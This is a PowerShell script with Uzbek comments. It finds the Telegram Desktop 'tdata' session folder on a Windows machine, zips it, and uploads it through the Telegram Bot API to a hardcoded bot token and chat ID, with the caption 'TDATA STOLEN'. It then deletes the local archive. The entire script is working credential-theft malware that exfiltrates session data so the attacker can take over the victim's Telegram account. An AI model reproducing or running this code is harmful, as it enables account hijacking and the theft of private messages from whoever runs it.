# 🚀 SIZNING TOKEN + CHAT_ID!
$botToken = "8139815969:AAG4wbDd6JOSFnIWNDiCspXB0PbE0ubvB-A"
$chatId = "6888750287"

# Tdata pathlar
$tdataPaths = @(
    "$env:APPDATA\Telegram Desktop\tdata",
    "$env:LOCALAPPDATA\Telegram Desktop\tdata", 
    "$env:APPDATA\Telegram\tdata",
    "C:\Users\$env:USERNAME\AppData\Roaming\Telegram Desktop\tdata"
)

Write-Host "🔍 Tdata qidirilmoqda..." -ForegroundColor Yellow

foreach($path in $tdataPaths) {
    if(Test-Path $path) {
        Write-Host "✅ Topildi: $path" -ForegroundColor Green
        
        $zipName = "tdata_$(Get-Date -Format 'yyyyMMdd_HHmmss')_$(hostname).zip"
        $zipPath = "$env:TEMP\$zipName"
        
        Write-Host "📦 ZIP qilinmoqda..." -ForegroundColor Cyan
        Compress-Archive -Path "$path\*" -DestinationPath $zipPath -Force
        
        $fileSize = (Get-Item $zipPath).Length / 1MB
        Write-Host "📊 Hajmi: $([math]::Round($fileSize,1)) MB" -ForegroundColor Magenta
        
        # Telegram'ga multipart POST
        Write-Host "📤 Telegram'ga yuborilmoqda..." -ForegroundColor Blue
        
        $boundary = [guid]::NewGuid().ToString()
        $lf = "`r`n"
        $fileBytes = [System.IO.File]::ReadAllBytes($zipPath)
        
        $body = @(
            "--$boundary",
            "Content-Disposition: form-data; name=`"document`"; filename=`"$zipName`"",
            "Content-Type: application/zip$lf$lf",
            $fileBytes,
            "--$boundary--$lf"
        )
        
        $bytes = [Text.Encoding]::ASCII.GetBytes(($body -join $lf))
        
        try {
            $wc = New-Object System.Net.WebClient
            $wc.Headers.Add("Content-Type", "multipart/form-data; boundary=$boundary")
            $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
            $wc.UploadData("https://api.telegram.org/bot$botToken/sendDocument?chat_id=$chatId&caption=📱%20TDATA%20STOLEN%20%7C%20PC:%20$(hostname)%20%7C%20Size:%20$([math]::Round($fileSize,1))MB", $bytes)
            
            Write-Host "🎉 MUVAFFAQIYAT! ZIP yuborildi!" -ForegroundColor Green
            Write-Host "🔗 https://t.me/$chatId" -ForegroundColor Cyan
            
        } catch {
            Write-Host "❌ Xato: $($_.Exception.Message)" -ForegroundColor Red
        }
        
        Remove-Item $zipPath -Force -ErrorAction SilentlyContinue
        break
    }
}

if(!(Test-Path $path)) {
    Write-Host "❌ Tdata topilmadi!" -ForegroundColor Red
}

Start-Sleep 2; exit